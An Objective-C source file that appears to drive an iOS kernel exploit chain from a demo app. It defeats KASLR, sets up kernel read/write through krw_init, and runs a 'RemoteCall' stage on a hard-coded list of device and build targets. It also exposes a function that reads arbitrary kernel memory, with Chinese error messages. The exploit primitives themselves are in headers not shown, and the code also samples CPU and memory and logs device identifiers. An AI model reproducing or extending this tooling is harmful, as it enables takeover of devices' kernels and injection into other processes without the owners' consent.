#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <sys/sysctl.h>
#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/processor_info.h>
#import <mach/vm_map.h>
#import <mach/vm_statistics.h>
#import <math.h>
#import <stdlib.h>

static NSString *gDemoLastError = nil;

static NSString *DemoSysctlString(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0)
        return @"?";
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0)
        return @"?";
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

static NSString *DemoAppVersion(void)
{
    NSDictionary *info = NSBundle.mainBundle.infoDictionary;
    return [NSString stringWithFormat:@"%@ (%@)",
        info[@"CFBundleShortVersionString"] ?: @"?",
        info[@"CFBundleVersion"] ?: @"?"];
}

static void DemoLog(NSString *line)
{
    NSString *full = [NSString stringWithFormat:@"[%@] %@",
        RCDuoLogPrefix(), line];
    NSLog(@"[Demo] %@", full);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[full stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @synchronized (handle) {
        @try {
            [handle writeData:data];
            [handle synchronizeFile];
        } @catch (__unused NSException *exception) {
        }
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    DemoLog(@"DUO WORKER prepare begin");
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    DemoLog(@"DUO WORKER server thread started");

    RCDuoWorkerIO io = {.fd = -1};
    NSError *connectError = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &connectError);
    DemoLog([NSString stringWithFormat:
        @"DUO WORKER connect=%d fd=%d error=%@",
        connected, io.fd,
        connectError.localizedDescription ?: @"none"]);
    NSError *attachError = nil;
    BOOL attached = connected &&
        krw_duo_attach_worker_io(&io, &attachError);
    DemoLog([NSString stringWithFormat:
        @"DUO WORKER attach=%d error=%@",
        attached, attachError.localizedDescription ?: @"none"]);
    NSError *remoteError = nil;
    BOOL passed = NO;
    if (attached) {
        DemoLog(@"DUO WORKER remote_call begin");
        passed = krw_duo_remote_call(^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &remoteError);
        DemoLog([NSString stringWithFormat:
            @"DUO WORKER remote_call result=%d error=%@",
            passed, remoteError.localizedDescription ?: @"none"]);
    }
    NSError *error = attachError ?: connectError ?: remoteError;

    if (attached) {
        krw_duo_detach_worker_io();
        DemoLog(@"DUO WORKER detached");
    }
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        NSError *quiesceError = nil;
        BOOL quiesced = RCDuoWorkerIOQuiesce(&io, &quiesceError);
        DemoLog([NSString stringWithFormat:
            @"DUO WORKER quiesce=%d error=%@",
            quiesced, quiesceError.localizedDescription ?: @"none"]);
        RCDuoWorkerIOClose(&io);
        DemoLog(@"DUO WORKER io closed");
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, RCDemoTarget target,
                      void (^report)(DemoPhase))
{
    if (!rc_compat_init(info.kernelSlide, target)) {
        DemoLog([NSString stringWithFormat:
            @"legacy RemoteCall constants unavailable for target %lu",
            (unsigned long)target]);
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRunModule(NSInteger module, NSInteger option, NSInteger accent,
                         NSString *text, NSString *fontName,
                         void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoSetPluginConfiguration(module, option, accent, text, fontName);
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        DemoLog([NSString stringWithFormat:
            @"RUN BEGIN pid=%d machine=%@ build=%@ board=%@ boot=%@ target=%lu module=%ld option=%ld accent=%ld app=%@ os=%@ args=%@",
            (int)NSProcessInfo.processInfo.processIdentifier,
            machine ?: @"?", build ?: @"?",
            DemoSysctlString("hw.target"),
            DemoSysctlString("kern.bootsessionuuid"),
            (unsigned long)target, (long)module, (long)option,
            (long)accent, DemoAppVersion(),
            NSProcessInfo.processInfo.operatingSystemVersionString ?: @"?",
            [arguments componentsJoinedByString:@" "]]);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            DemoLog(@"RUN END result=FAIL reason=unsupported-target");
            report(DemoPhaseFailed);
            return;
        }

        BOOL legacyTarget = target == RCDemoTargetLegacy24B156 ||
            target == RCDemoTargetLegacy24B119;
        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446 ||
            target == RCDemoTargetDuo24B91034 ||
            target == RCDemoTargetX1PhoneProMax24A446 ||
            target == RCDemoTargetDuo24B156H18 ||
            target == RCDemoTargetDuo24B156H18_3 ||
            target == RCDemoTargetX1Phone24A437;
        BOOL supportedModule =
            (module >= DemoModuleOverlay && module <= DemoModuleBeautify) ||
            module == DemoModuleDesktopSuite;
        if (!supportedModule ||
            (module != DemoModuleOverlay && !x1RemoteCall)) {
            DemoLog([NSString stringWithFormat:
                @"RUN END result=FAIL reason=unsupported-module module=%ld target=%lu",
                (long)module, (unsigned long)target]);
            report(DemoPhaseFailed);
            return;
        }
        if (legacyTarget) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                DemoLog(@"RUN END result=FAIL reason=legacy-bulk-admit");
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            DemoLog([NSString stringWithFormat:
                @"RUN END result=FAIL reason=krw-init error=%@",
                krw_last_error() ?: @"unknown"]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, target, report);
        DemoLog([NSString stringWithFormat:
            @"RUN END result=%@ path=%@",
            passed ? @"PASS" : @"FAIL",
            x1RemoteCall ? @"duo-remotecall" : @"legacy"]);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    RemoteCallRunModule(DemoModuleOverlay, 0, 0, nil, nil, phase);
}

NSString *DemoLastError(void)
{
    return gDemoLastError ?: @"";
}

NSString *DemoBootSessionUUID(void)
{
    return DemoSysctlString("kern.bootsessionuuid");
}

NSDictionary *DemoKernelStart(void)
{
    gDemoLastError = nil;
    NSMutableString *log = [NSMutableString string];
    if (!krw_is_ready()) {
        int status = krw_init(^(NSString *line) {
            @synchronized (log) {
                [log appendFormat:@"%@\n", line ?: @""];
            }
        });
        if (status != KRWStatusOK) {
            gDemoLastError = [NSString stringWithFormat:
                @"内核初始化失败: %d (%@)", status,
                krw_last_error() ?: @"unknown"];
            return nil;
        }
    } else {
        [log appendString:@"内核读写已处于就绪状态\n"];
    }
    if (!krw_is_ready()) {
        gDemoLastError = @"内核初始化后未进入就绪状态";
        return nil;
    }
    KRWInfo info = krw_info();
    NSMutableString *fullLog = [NSMutableString string];
    @synchronized (log) {
        [fullLog appendString:log];
    }
    [fullLog appendFormat:
        @"slide=0x%016llx base=0x%016llx\nreadable=0x%016llx..0x%016llx\ncapabilities=0x%llx",
        info.kernelSlide, info.kernelBase, info.readableBase,
        info.readableBase + info.readableSize, info.capabilities];
    return @{
        @"slide": @(info.kernelSlide),
        @"base": @(info.kernelBase),
        @"readableBase": @(info.readableBase),
        @"readableSize": @(info.readableSize),
        @"capabilities": @(info.capabilities),
        @"readSize": @(info.primitiveReadSize),
        @"sourceGuardSize": @(info.sourceGuardSize),
        @"bulkWindowSize": @(info.bulkReadWindowSize),
        @"scratchBase": @(info.reversibleScratchBase),
        @"scratchSize": @(info.reversibleScratchSize),
        @"log": fullLog,
        @"ready": @(krw_is_ready()),
    };
}

NSData *DemoKernelReadBytes(uint64_t address, NSUInteger size)
{
    gDemoLastError = nil;
    if (size == 0 || size > 256) {
        gDemoLastError = @"读取长度必须在 1 到 256 字节之间";
        return nil;
    }
    if ((address >> 48) != 0xffff) {
        gDemoLastError = @"请输入内核地址（0xfffffff...）";
        return nil;
    }
    if (!krw_is_ready()) {
        gDemoLastError = @"内核读写尚未启动";
        return nil;
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    int status = krw_kreadbuf(address, data.mutableBytes, size);
    if (status != KRWStatusOK) {
        gDemoLastError = [NSString stringWithFormat:
            @"读取 0x%016llx (%lu 字节) 失败: %d (%@)", address,
            (unsigned long)size, status, krw_last_error() ?: @"unknown"];
        return nil;
    }
    return data;
}

NSDictionary *DemoRealtimeSample(void)
{
    static NSObject *lock = nil;
    static dispatch_once_t onceToken;
    static uint64_t previousTotal = 0;
    static uint64_t previousBusy = 0;
    static BOOL hasPrevious = NO;
    dispatch_once(&onceToken, ^{
        lock = [NSObject new];
    });
    @synchronized (lock) {
        double cpuPercent = 0;
        natural_t cpuCount = 0;
        processor_info_array_t cpuInfo = NULL;
        mach_msg_type_number_t infoCount = 0;
        kern_return_t kr = host_processor_info(
            mach_host_self(), PROCESSOR_CPU_LOAD_INFO, &cpuCount, &cpuInfo,
            &infoCount);
        if (kr == KERN_SUCCESS && cpuInfo) {
            processor_cpu_load_info_t load =
                (processor_cpu_load_info_t)cpuInfo;
            uint64_t user = 0, system = 0, idle = 0, nice = 0;
            for (natural_t index = 0; index < cpuCount; ++index) {
                user += load[index].cpu_ticks[CPU_STATE_USER];
                system += load[index].cpu_ticks[CPU_STATE_SYSTEM];
                idle += load[index].cpu_ticks[CPU_STATE_IDLE];
                nice += load[index].cpu_ticks[CPU_STATE_NICE];
            }
            uint64_t total = user + system + idle + nice;
            uint64_t busy = user + system + nice;
            if (hasPrevious && total > previousTotal &&
                total - previousTotal > 0) {
                cpuPercent = 100.0 *
                    (double)(busy - previousBusy) /
                    (double)(total - previousTotal);
                if (cpuPercent < 0) cpuPercent = 0;
                if (cpuPercent > 100) cpuPercent = 100;
            }
            previousTotal = total;
            previousBusy = busy;
            hasPrevious = YES;
            vm_deallocate(mach_task_self(), (vm_address_t)cpuInfo,
                          sizeof(integer_t) * infoCount);
        }

        vm_statistics64_data_t vmstat = {0};
        mach_msg_type_number_t vmCount = HOST_VM_INFO64_COUNT;
        kern_return_t vmKr = host_statistics64(
            mach_host_self(), HOST_VM_INFO64, (host_info64_t)&vmstat,
            &vmCount);
        vm_size_t pageSize = 0;
        host_page_size(mach_host_self(), &pageSize);
        uint64_t totalMemory = 0;
        size_t memorySize = sizeof(totalMemory);
        sysctlbyname("hw.memsize", &totalMemory, &memorySize, NULL, 0);
        uint64_t usedMemory = 0, freeMemory = 0;
        if (vmKr == KERN_SUCCESS && pageSize) {
            usedMemory = ((uint64_t)vmstat.active_count +
                          (uint64_t)vmstat.wire_count +
                          (uint64_t)vmstat.compressor_page_count) * pageSize;
            freeMemory = ((uint64_t)vmstat.free_count +
                          (uint64_t)vmstat.inactive_count +
                          (uint64_t)vmstat.speculative_count) * pageSize;
        }
        double load[3] = {0, 0, 0};
        (void)getloadavg(load, 3);
        return @{
            @"cpu": @(cpuPercent),
            @"memoryUsed": @(usedMemory),
            @"memoryFree": @(freeMemory),
            @"memoryTotal": @(totalMemory),
            @"load1": @(load[0]),
            @"load5": @(load[1]),
            @"load15": @(load[2]),
            @"cpuCount": @((unsigned long long)cpuCount),
        };
    }
}
